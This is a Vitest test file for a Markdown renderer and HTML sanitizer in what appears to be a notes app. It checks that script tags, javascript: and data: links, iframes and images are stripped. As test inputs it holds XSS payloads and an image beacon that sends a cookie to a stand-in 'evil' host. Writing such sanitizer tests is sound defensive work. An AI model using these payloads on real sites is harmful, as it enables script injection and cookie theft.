import { describe, expect, it } from "vitest";
import { renderMarkdownToSafeHtml, sanitizeNoteHtml } from "./markdown";

describe("renderMarkdownToSafeHtml", () => {
  it("renders bold/italic/code", () => {
    const out = renderMarkdownToSafeHtml("**hello** _world_ `code`");
    expect(out).toContain("<strong>hello</strong>");
    expect(out).toContain("<em>world</em>");
    expect(out).toContain("<code>code</code>");
  });

  it("drops <script> tags entirely", () => {
    const out = renderMarkdownToSafeHtml("<script>alert(1)</script>safe");
    expect(out).not.toContain("<script>");
    expect(out).toContain("safe");
  });

  it("strips images — beacon channel via attacker CDN is closed", () => {
    const out = renderMarkdownToSafeHtml("![x](http://evil/?cookie=x)");
    expect(out).not.toContain("<img");
    expect(out).not.toMatch(/src=/);
  });

  it("rejects javascript: links", () => {
    const out = renderMarkdownToSafeHtml("[click](javascript:alert(1))");
    expect(out).not.toContain("javascript:");
  });

  it("rejects data: links", () => {
    const out = renderMarkdownToSafeHtml("[x](data:text/html,<x>)");
    expect(out).not.toContain("data:");
  });

  it("keeps http(s) links", () => {
    const out = renderMarkdownToSafeHtml("[go](https://example.com/a)");
    expect(out).toContain('href="https://example.com/a"');
  });
});

describe("sanitizeNoteHtml", () => {
  it("keeps formatting tags from TipTap output", () => {
    const out = sanitizeNoteHtml("<p>hello <strong>world</strong></p>");
    expect(out).toContain("<strong>world</strong>");
  });

  it("drops embedded <script>", () => {
    const out = sanitizeNoteHtml("<p>x</p><script>alert(1)</script>");
    expect(out).not.toContain("<script>");
  });

  it("strips raw <img> tags injected by a malicious client", () => {
    const out = sanitizeNoteHtml('<p><img src="http://x"/></p>');
    expect(out).not.toContain("<img");
  });

  it("drops <iframe>", () => {
    const out = sanitizeNoteHtml('<iframe src="https://evil"></iframe>');
    expect(out).not.toContain("<iframe");
  });
});
